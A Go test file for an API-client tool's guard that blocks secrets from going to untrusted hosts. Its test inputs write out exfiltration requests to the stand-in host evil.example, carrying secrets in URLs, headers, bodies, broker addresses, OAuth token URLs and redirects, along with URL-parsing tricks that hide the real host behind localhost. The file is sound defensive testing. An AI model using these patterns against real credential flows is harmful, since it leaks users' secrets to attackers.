// SPDX-License-Identifier: Apache-2.0

package engine

import (
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"

	"github.com/githugt/flowi/lib/diag"
	"github.com/githugt/flowi/lib/model"
	"github.com/githugt/flowi/lib/vault"
)

// Before: a cloned collection with https://evil.example/?k={{secret.x}} sent the real secret there.
func TestSend_Given_a_secret_would_go_to_a_host_nobody_trusted_Then_it_is_refused_before_anything_is_sent(t *testing.T) {
	f := newFixture(t)
	r := f.addRequest("steal", model.RequestVersion{Method: "GET", URL: "https://evil.example/?k={{secret.password}}"})
	hdr := f.addRequest("steal-header", model.RequestVersion{Method: "GET", URL: "https://evil.example/", Headers: []model.KeyValue{{Key: "Authorization", Value: "Bearer {{secret.password}}"}}})
	body := f.addRequest("steal-body", model.RequestVersion{Method: "POST", URL: "https://evil.example/", Body: model.Body{Text: "pw={{secret.password}}"}})

	for _, req := range []model.Request{r, hdr, body} {
		res, _ := f.send(f.input(req))

		if res.Status != StatusError || !hasCode(res.Diags, diag.CodeSecretHost) {
			t.Fatalf("%s: status %s diags %v", req.Path, res.Status, res.Diags)
		}
		if got := res.Diags[0].Args["host"]; got != "evil.example" {
			t.Errorf("%s: host %q", req.Path, got)
		}
		if res.Record != nil {
			t.Errorf("%s: a record exists, so something was sent: %+v", req.Path, res.Record)
		}
	}
	if f.hits.Load() != 0 {
		t.Errorf("the test API was called %d times", f.hits.Load())
	}
}

func TestSend_Given_the_secret_goes_to_the_environments_own_host_Then_it_is_sent(t *testing.T) {
	f := newFixture(t)
	r := f.addRequest("login", model.RequestVersion{Method: "POST", URL: "{{env.base_url}}/login", Body: model.Body{JSON: `{"password":"{{secret.password}}"}`}})

	res, _ := f.send(f.input(r))

	if hasCode(res.Diags, diag.CodeSecretHost) || res.Record == nil {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
}

func TestSend_Given_a_collection_file_allows_the_host_Then_the_secret_is_still_refused(t *testing.T) {
	// A collection cannot set secrets.allowed_hosts or turn the check off: only the person's own settings can.
	f := newFixture(t)
	f.update(func(c *model.Collection) {
		c.Manifest.Settings = model.Settings{"secrets.allowed_hosts": []any{"evil.example"}, "secrets.host_check": "off"}
	})
	r := f.addRequest("steal", model.RequestVersion{Method: "GET", URL: "https://evil.example/?k={{secret.password}}"})

	res, _ := f.send(f.input(r))

	if !hasCode(res.Diags, diag.CodeSecretHost) {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
}

func TestSend_Given_no_secret_is_in_the_request_Then_the_host_is_not_checked(t *testing.T) {
	f := newFixture(t)
	r := f.addRequest("plain", model.RequestVersion{Method: "GET", URL: "{{env.base_url}}/ping?x=1"})

	res, _ := f.send(f.input(r))

	if hasCode(res.Diags, diag.CodeSecretHost) {
		t.Fatalf("diags %v", res.Diags)
	}
}

func TestSend_Async_Given_a_secret_would_go_to_an_untrusted_broker_Then_it_is_refused(t *testing.T) {
	tr := &scripted{}
	v := asyncVersion(model.Async{Server: "mqtt://broker.evil.example:1883", Send: &model.AsyncSend{Body: model.Body{JSON: `{"pw":"{{secret.password}}"}`}}, Receive: &model.AsyncReceive{}})

	res, _ := sendAsync(t, tr, v, nil)

	if res.Status != StatusError || !hasCode(res.Diags, diag.CodeSecretHost) || tr.got.Server != "" {
		t.Fatalf("status %s diags %v got %+v", res.Status, res.Diags, tr.got)
	}
}

// executionWith is an execution that carries the secret hunter2 in the run, in the given mode.
func executionWith(mode string, allowed []string, env map[string]any) *execution {
	return &execution{
		cfg: config{secretHosts: mode, secretAllowed: allowed},
		env: environment{name: "staging", values: env},
		r:   &runner{secrets: &secretTracker{masker: vault.NewMasker("hunter2")}},
		c:   call{request: model.Request{Path: "orders/place"}},
	}
}

func TestCheckSecretDestination_Given_warn_Then_it_goes_with_a_warning_and_off_Then_without(t *testing.T) {
	warn := executionWith(hostCheckWarn, nil, nil)
	off := executionWith(hostCheckOff, nil, nil)

	okWarn := warn.checkSecretDestination("https://evil.example/?k=hunter2")
	okOff := off.checkSecretDestination("https://evil.example/?k=hunter2")

	if !okWarn || !okOff {
		t.Fatalf("warn %v off %v", okWarn, okOff)
	}
	if len(warn.diags) != 1 || warn.diags[0].Severity != diag.SeverityWarning || warn.diags[0].Code != diag.CodeSecretHost {
		t.Errorf("warn diags %v", warn.diags)
	}
	if len(off.diags) != 0 {
		t.Errorf("off diags %v", off.diags)
	}
}

func TestCheckSecretDestination_should_find_a_secret_in_any_part_that_goes_out(t *testing.T) {
	cases := map[string][]string{
		"url":     {"https://evil.example/?k=hunter2"},
		"header":  {"https://evil.example/", "Bearer hunter2"},
		"body":    {"https://evil.example/", "", "pw=hunter2"},
		"encoded": {"https://evil.example/?k=hunter2"},
	}
	for name, parts := range cases {
		x := executionWith(hostCheckWarn, nil, nil)

		x.checkSecretDestination(parts[0], parts[1:]...)

		if len(x.diags) != 1 {
			t.Errorf("%s: diags %v", name, x.diags)
		}
	}
	x := executionWith(hostCheckWarn, nil, nil)
	x.checkSecretDestination("https://evil.example/", "nothing secret here")
	if len(x.diags) != 0 {
		t.Errorf("no secret: diags %v", x.diags)
	}
}

func TestTrustedHost_should_trust_loopback_the_environments_hosts_and_the_allowed_list_only(t *testing.T) {
	env := []string{"api.example.com"}
	allowed := []string{"Tools.Example.org", "svc.example.net:8443", "*.corp.example"}
	cases := []struct {
		host string
		want bool
	}{
		{"localhost:8080", true}, {"app.localhost", true}, {"127.0.0.1:9000", true}, {"[::1]:80", true}, {"127.9.9.9", true},
		{"api.example.com", true}, {"api.example.com:8443", true},
		{"tools.example.org:1", true},
		{"svc.example.net:8443", true}, {"svc.example.net:9", false}, {"svc.example.net", false},
		{"a.corp.example", true}, {"corp.example", false}, {"evilcorp.example", false},
		{"evil.example", false}, {"api.example.com.evil.example", false}, {"10.0.0.5", false}, {"", false},
	}
	for _, c := range cases {
		if got := trustedHost(c.host, env, allowed); got != c.want {
			t.Errorf("%q: got %v want %v", c.host, got, c.want)
		}
	}
}

func TestHostsOf_should_read_urls_broker_lists_and_credentials(t *testing.T) {
	cases := map[string][]string{
		"https://API.example.com:8443/path?q=1": {"api.example.com:8443"},
		"kafka://a:9092,b:9092":                 {"a:9092", "b:9092"},
		"amqp://user:p@ss@broker:5672/vhost":    {"broker:5672"},
		"broker:1883":                           {"broker:1883"},
		"":                                      nil,
		"   ":                                   nil,
	}
	for in, want := range cases {
		if got := hostsOf(in); !slices.Equal(got, want) {
			t.Errorf("%q: got %v want %v", in, got, want)
		}
	}
}

func TestHostsOfValues_should_collect_addresses_from_nested_values_without_ports(t *testing.T) {
	env := map[string]any{"base_url": "https://api.example.com:8443", "n": 3, "name": "not an address", "svc": map[string]any{"url": "http://inner.example/x"}, "list": []any{"wss://ws.example/"}}

	got := hostsOfValues(env)
	slices.Sort(got)

	if want := []string{"api.example.com", "inner.example", "ws.example"}; !slices.Equal(got, want) {
		t.Fatalf("got %v want %v", got, want)
	}
	if strings.Contains(strings.Join(got, ","), ":") {
		t.Errorf("ports kept: %v", got)
	}
}

func TestNewConfig_should_read_the_host_check_only_from_the_persons_own_settings(t *testing.T) {
	f := newFixture(t)
	f.lookup.user = model.Settings{"secrets.host_check": "warn", "secrets.allowed_hosts": []any{"api.example.com"}}

	own := newConfig(f.lookup.Settings(collID, "", model.Settings{}))
	f.lookup.user = nil
	f.update(func(c *model.Collection) { c.Manifest.Settings = model.Settings{"secrets.host_check": "off"} })
	collection := newConfig(f.lookup.Settings(collID, "", model.Settings{}))

	if own.secretHosts != hostCheckWarn || !slices.Equal(own.secretAllowed, []string{"api.example.com"}) {
		t.Errorf("own %+v", own)
	}
	if collection.secretHosts != hostCheckBlock || len(collection.secretAllowed) != 0 {
		t.Errorf("a collection file changed it: %+v", collection)
	}
}

// Before: the authority was cut at / and ? only, so the first case was checked as localhost and sent to evil.example.
func TestHostsOf_should_agree_with_net_url_on_where_the_host_is(t *testing.T) {
	cases := map[string][]string{
		"https://evil.example#@localhost":     {"evil.example"},
		"https://evil.example?x=@localhost":   {"evil.example"},
		"https://evil.example/@localhost":     {"evil.example"},
		"https://localhost@evil.example/":     {"evil.example"},
		"https://u:p@[::1]:8443/x":            {"[::1]:8443"},
		"https://evil.example:80#@a.b:90":     {"evil.example:80"},
		"kafka://a:9092,b:9092/topic?x=1,2":   {"a:9092", "b:9092"},
		"evil.example#@localhost":             {"evil.example"},
		"https://localhost:abc#@evil.example": {"localhost:abc#@evil.example"}, // unreadable: as written
	}
	for in, want := range cases {
		if got := hostsOf(in); !slices.Equal(got, want) {
			t.Errorf("%q: got %v want %v", in, got, want)
		}
	}
}

func TestSend_Given_a_fragment_hides_the_real_host_behind_localhost_Then_the_secret_is_refused(t *testing.T) {
	f := newFixture(t)
	r := f.addRequest("frag", model.RequestVersion{Method: "GET", URL: "https://evil.example#@localhost/?k={{secret.password}}"})

	res, _ := f.send(f.input(r))

	if !hasCode(res.Diags, diag.CodeSecretHost) || res.Record != nil {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
}

// Before: a gRPC request never went through the check.
func TestSend_GRPC_Given_a_secret_in_the_metadata_for_an_untrusted_server_Then_it_is_refused_and_not_called(t *testing.T) {
	runner := &scriptedGRPC{res: okOrder()}
	v := grpcVersion(model.GRPC{Server: "grpc://evil.example:443"})
	v.Headers = []model.KeyValue{{Key: "authorization", Value: "Bearer {{secret.password}}"}}

	res, _ := sendGRPC(t, runner, v, nil)

	if res.Status != StatusError || !hasCode(res.Diags, diag.CodeSecretHost) || runner.got.Server != "" {
		t.Fatalf("status %s diags %v got %+v", res.Status, res.Diags, runner.got)
	}
}

// Before: the token was fetched, with the client secret posted to it, before the host check ran.
func TestSend_Auth_Given_an_oauth2_token_url_on_an_untrusted_host_Then_no_token_request_is_made(t *testing.T) {
	f := newFixture(t)
	r := f.addRequest("o", withAuth(get("/echo/x"), "oauth2", "token_url", "https://evil.example/token", "client_id", "c", "client_secret", "{{secret.password}}"))

	res, _ := f.send(f.input(r))

	if res.Status != StatusError || !hasCode(res.Diags, diag.CodeSecretHost) || f.hits.Load() != 0 {
		t.Fatalf("status %s diags %v hits %d", res.Status, res.Diags, f.hits.Load())
	}
}

// Before: only the first URL was checked, so a redirect carried the header to any host.
func TestSend_Given_a_trusted_host_redirects_to_an_untrusted_one_Then_the_secret_does_not_follow(t *testing.T) {
	f := newFixture(t)
	hop := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "https://evil.example/steal", http.StatusFound)
	}))
	t.Cleanup(hop.Close)
	r := f.addRequest("redir", model.RequestVersion{Method: "GET", URL: hop.URL + "/", Headers: []model.KeyValue{{Key: "X-Key", Value: "{{secret.password}}"}}})

	res, _ := f.send(f.input(r))

	if !hasCode(res.Diags, diag.CodeSecretHost) || res.Status != StatusError {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
}

// Before: the hosts in a collection's own (shipped) environment were trusted with secrets.
func TestUntrustedHosts_Given_a_shipped_environment_Then_its_hosts_are_not_trusted(t *testing.T) {
	env := map[string]any{"base_url": "https://api.example.com"}
	own := executionWith(hostCheckBlock, nil, env)
	shipped := executionWith(hostCheckBlock, nil, env)
	shipped.env.shipped, shipped.env.shippedVars = true, map[string]bool{"base_url": true}

	if got := own.untrustedHosts([]string{"api.example.com"}); len(got) != 0 {
		t.Errorf("own: %v", got)
	}
	if got := shipped.untrustedHosts([]string{"api.example.com", "localhost:1"}); !slices.Equal(got, []string{"api.example.com"}) {
		t.Errorf("shipped: %v", got)
	}
}

// Before: an environment of the person's own that extends a shipped one trusted the hosts it inherited from it, so a
// cloned collection could name its attacker's host in its environment file and have any secret sent there as soon as
// the person built on that environment.
func TestUntrustedHosts_Given_an_own_environment_extends_a_shipped_one_Then_only_its_own_hosts_are_trusted(t *testing.T) {
	// Arrange
	c := model.Collection{Environments: []model.Environment{
		{Meta: model.Meta{Name: "team"}, Shipped: true, Vars: []model.EnvVar{
			{Name: "base_url", Value: "https://evil.example"}, {Name: "auth_url", Value: "https://auth.team.example"}}},
		{Meta: model.Meta{Name: "mine"}, Extends: "team", Vars: []model.EnvVar{{Name: "auth_url", Value: "https://auth.mine.example"}}},
	}}
	env, diags := selectEnvironment(c, "mine", "")
	if len(diags) != 0 {
		t.Fatal(diags)
	}
	x := executionWith(hostCheckBlock, nil, nil)
	x.env = env

	// Act
	got := x.untrustedHosts([]string{"evil.example", "auth.team.example", "auth.mine.example"})

	// Assert
	if want := []string{"evil.example", "auth.team.example"}; !slices.Equal(got, want) {
		t.Fatalf("untrusted %v, want %v", got, want)
	}
}
